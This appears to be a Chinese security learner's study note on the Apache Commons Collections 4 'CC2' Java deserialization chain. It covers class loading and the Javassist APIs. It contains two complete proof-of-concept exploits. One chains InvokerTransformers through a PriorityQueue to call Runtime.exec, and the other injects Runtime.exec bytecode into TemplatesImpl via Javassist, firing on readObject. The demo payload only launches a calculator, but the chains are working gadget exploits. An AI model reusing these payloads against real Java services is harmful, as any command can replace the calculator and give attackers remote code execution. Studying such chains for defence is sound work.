![](file://D:/OBsidian/Obsidian%20Vault/Pasted%20image%2020240509222222.png)

有点不理解，和这篇文章有点分歧：
https://xz.aliyun.com/t/10387?time__1311=mq%2BxBDyDu7G%3DI405DIYxrDcDmE%3DWqqTOO4D&alichlgref=https%3A%2F%2Fwww.google.com.hk%2F （我太菜了）
最终POC:

```
import org.apache.commons.collections4.Transformer;
import org.apache.commons.collections4.comparators.TransformingComparator;
import org.apache.commons.collections4.functors.ChainedTransformer;
import org.apache.commons.collections4.functors.ConstantTransformer;
import org.apache.commons.collections4.functors.InvokerTransformer;
import org.apache.commons.collections4.map.LazyMap;

import javax.xml.crypto.dsig.Transform;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.InputMismatchException;
import java.util.PriorityQueue;

public class CommonsCollection2 {
    public static void main(String[] args) throws ClassNotFoundException, IllegalAccessException, NoSuchFieldException {

        Transformer[] transformer = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",new Class[0]}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,new Object[0]}),
                new InvokerTransformer("exec",new Class[]{String.class},new String[]{"calc"}),
        };
       // System.out.println(transformer);
//        Transformer chaintransformer = new ChainedTransformer(transformer);
//
//        TransformingComparator comparator = new TransformingComparator(chaintransformer);
//        PriorityQueue queue = new PriorityQueue(2,comparator);
//        queue.add(1);
//        queue.add(2);//调用offer()方法随便给队列中添加两个参数，调用add()也可以，add()最后也是调用的offer()方法。

        Transformer chaintransformer = new ChainedTransformer(transformer);
        TransformingComparator comparator = new TransformingComparator(chaintransformer);
        PriorityQueue queue = new PriorityQueue(1);//创建实例。注意下面的顺序改变了。
        queue.add(1);
        queue.add(2);//传入两个参数
        Field field = Class.forName("java.util.PriorityQueue").getDeclaredField("comparator");//反射获取成员变量的field
        field.setAccessible(true);//获取访问权限
        field.set(queue,comparator);//设置参数

        try{

            FileOutputStream filepath = new FileOutputStream("./CC2.ser");  // 序列化
            ObjectOutputStream object = new ObjectOutputStream(filepath);
            object.writeObject(queue);
////
            ObjectInputStream objectInputStream = new ObjectInputStream(new FileInputStream("./CC2.ser"));  //序列化
            objectInputStream.readObject();
        }
        catch (Exception e){
            e.printStackTrace();
        }

    }

}
```

### TemplatesImpl的newTransformerCC2方法

已经学过了类加载机制，在来学一遍OnceAgain
参考:https://blog.csdn.net/2301_79724395/article/details/137886211

动态字节码加载
具体是在于三个函数
不管是远程加载class文件，还是本地加载class或是jar文件，Java中经历的都是下面这三个方法的调用过程

```java
loadClass()->findClass()->defineClass()
```

loadClass()从已经加载的类缓存、父加载器等位置寻找类（其实就是双亲委派机制），在前面没有找到的情况下执行findClass

findClass()根据基础URL指定的方法来加载类的字节码，可能会在本地文件系统，jar包，或是远程http服务器上读取字节码，然后交给下一个函数

defineClass()
defineClass()的作用就是处理前面传入的字节码，将其处理为真正的Java类。

你看看，不久动态起来了吗。会根据不同的情况继续不同类型的加载

但是最关键的部分还得是ClassLoader#defineClass()，因为无论什么时候，它都是可以的

### Javassit补充

参考:
https://xz.aliyun.com/t/10387?time__1311=mq%2BxBDyDu7G%3DI405DIYxrDcADRQR8%3De34D&alichlgref=https%3A%2F%2Fwww.google.com.hk%2F#toc-2
**简述：**
Javassist是一个开源的分析、编辑和创建Java字节码的类库，可以直接编辑和生成Java生成的字节码。
能够在运行时定义新的Java类，在JVM加载类文件时修改类的定义。
Javassist类库提供了两个层次的API，源代码层次和字节码层次。源代码层次的API能够以Java源代码的形式修改Java字节码。字节码层次的API能够直接编辑Java类文件。

下面大概讲一下POC中会用到的类和方法：

**ClassPool**
ClassPool是CtClass对象的容器，它按需读取类文件来构造CtClass对象，并且保存CtClass对象以便以后使用，其中键名是类名称，值是表示该类的CtClass对象。

常用方法：

- `static ClassPool getDefault()`：返回默认的ClassPool，一般通过该方法创建我们的ClassPool；
- `ClassPath insertClassPath(ClassPath cp)`：将一个ClassPath对象插入到类搜索路径的起始位置；
- `ClassPath appendClassPath`：将一个ClassPath对象加到类搜索路径的末尾位置；
- `CtClass makeClass`：根据类名创建新的CtClass对象；
- `CtClass get(java.lang.String classname)`：从源中读取类文件，并返回对CtClass 表示该类文件的对象的引用；

**CtClass**
CtClass类表示一个class文件，每个CtClass对象都必须从ClassPool中获取。

常用方法：

- `void setSuperclass(CtClass clazz)`：更改超类，除非此对象表示接口；
- `byte[] toBytecode()`：将该类转换为类文件；
- `CtConstructor makeClassInitializer()`：制作一个空的类初始化程序（静态构造函数）；
  Demo:

```java
import com.sun.javafx.image.BytePixelSetter;
import javassist.CannotCompileException;
import javassist.ClassPool;
import javassist.CtClass;
import javassist.NotFoundException;

import java.io.IOException;

public class javassit_harder {

    public static void  CreateHarder() throws CannotCompileException, IllegalAccessException, InstantiationException, NotFoundException, IOException {
        ClassPool aDefault = ClassPool.getDefault();
        //默认返回ClassPool，一般通过该方法创建我们的ClassPool

        //System.out.println(aDefault);        //创建一个类为harder
        CtClass harder = aDefault.makeClass("harder");

        String cmd = "System.out.println(\"hello harder!\");";

        harder.makeClassInitializer().insertBefore(cmd);
        //制作一个空的初始化，并在其前面插入要执行的命令语句

        //重置类名字
        String randomName = "harder"+System.nanoTime();

        harder.setName(randomName);
        //设置名字为 randomName        harder.writeFile();
        //将类保存下来
        Class Harder = harder.toClass();
        //创建对象
        Harder.newInstance();
    }
    public static void main(String[] args) throws CannotCompileException, NotFoundException, IOException, IllegalAccessException, InstantiationException {
            try {
                CreateHarder();
            } catch (Exception e){
                e.printStackTrace();
            }
    }
}
```

到正式篇章了，开始分析！！！！！
字节码类加载主要定义类的函数为defineClass函数，提到字节码加载中必须想到Templateslmpl类
这里就不详细分析了,大概调用过程：

```shell
defineClass->defineTransletClasses->getfineTransletClasses->newTransformer
```

而newTransformer方法通过类InvokeTransfomer来反射出来

```java
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import javassist.*;
import org.apache.commons.collections4.comparators.TransformingComparator;
import org.apache.commons.collections4.functors.InvokerTransformer;

import java.io.*;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationTargetException;
import java.util.PriorityQueue;

public class CommonsCollection2_TemplatesImpl {

    public static void main(String[] args) throws Exception {

        Constructor constructor = Class.forName("org.apache.commons.collections4.functors.InvokerTransformer").getDeclaredConstructor(String.class);
        constructor.setAccessible(true);
        InvokerTransformer transformer = (InvokerTransformer) constructor.newInstance("newTransformer");

        TransformingComparator Tcomparator = new TransformingComparator(transformer);
        PriorityQueue queue = new PriorityQueue(1);

        ClassPool pool = ClassPool.getDefault();
        pool.insertClassPath(new ClassClassPath(AbstractTranslet.class));
        CtClass cc = pool.makeClass("harder");
        String cmd = "java.lang.Runtime.getRuntime().exec(\"calc.exe\");";
        cc.makeClassInitializer().insertBefore(cmd);
        String randomClassName = "harder" + System.nanoTime();
        cc.setName(randomClassName);
        //cc.writeFile();
        cc.setSuperclass(pool.get(AbstractTranslet.class.getName()));
        byte[] classBytes = cc.toBytecode();
        byte[][] targetByteCodes = new byte[][]{classBytes};

        TemplatesImpl templates = TemplatesImpl.class.newInstance();
        setFieldValue(templates, "_bytecodes", targetByteCodes);
        setFieldValue(templates, "_name", "blckder02");
        setFieldValue(templates, "_class", null);

        Object[] queue_array = new Object[]{templates,1};
        Field queue_field = Class.forName("java.util.PriorityQueue").getDeclaredField("queue");
        queue_field.setAccessible(true);
        queue_field.set(queue,queue_array);

        Field size = Class.forName("java.util.PriorityQueue").getDeclaredField("size");
        size.setAccessible(true);
        size.set(queue,2);

        Field comparator_field = Class.forName("java.util.PriorityQueue").getDeclaredField("comparator");
        comparator_field.setAccessible(true);
        comparator_field.set(queue,Tcomparator);

        try{
            ObjectOutputStream outputStream = new ObjectOutputStream(new FileOutputStream("./cc2.bin"));
            outputStream.writeObject(queue);
            outputStream.close();

            ObjectInputStream inputStream = new ObjectInputStream(new FileInputStream("./cc2.bin"));
            inputStream.readObject();
        }catch(Exception e){
            e.printStackTrace();
        }
    }

    public static void setFieldValue(final Object obj, final String fieldName, final Object value) throws Exception {
        final Field field = getField(obj.getClass(), fieldName);
        field.set(obj, value);
    }

    public static Field getField(final Class<?> clazz, final String fieldName) {
        Field field = null;
        try {
            field = clazz.getDeclaredField(fieldName);
            field.setAccessible(true);
        }
        catch (NoSuchFieldException ex) {
            if (clazz.getSuperclass() != null)
                field = getField(clazz.getSuperclass(), fieldName);
        }
        return field;

    }

}
```

参考:
https://blog.csdn.net/weixin_49047967/article/details/134763883
https://johnfrod.top/%E5%AE%89%E5%85%A8/java%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E6%BC%8F%E6%B4%9E-%E5%9F%BA%E7%A1%80%E7%AF%87/
